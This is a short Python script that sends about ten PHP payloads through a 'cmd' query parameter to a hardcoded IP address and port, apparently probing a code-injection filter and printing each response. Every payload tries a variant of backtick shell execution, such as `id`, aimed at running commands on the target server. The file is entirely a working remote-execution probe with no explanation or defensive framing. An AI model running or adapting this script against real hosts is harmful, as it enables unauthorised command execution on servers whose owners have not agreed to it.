import urllib.request, urllib.parse
T="http://211.103.180.146:34520/"
def run(label, php):
    url=T+"?cmd="+urllib.parse.quote(php, safe="")
    b=urllib.request.urlopen(url, timeout=25).read()
    print(f"[{label:24}] php={php!r:28} net={b[80:][:90]!r}")

run("echo 1?",        "echo 1?")
run("echo 1?>x",      "echo 1?>x")
run("echo 1>",        "echo 1>")
run("echo `id`",      "echo `id`")
run("echo `id`;x",    "echo `id`;x")
run("print `id`",     "print(`id`)")
run("print(`id`)>",   "print(`id`)>")
run("print(`id`)0?>x","print(`id`)0?>x")
run("echo(`id`)?>x",  "echo(`id`)?>x")
run("`id`?1:0",       "`id`?1:0")
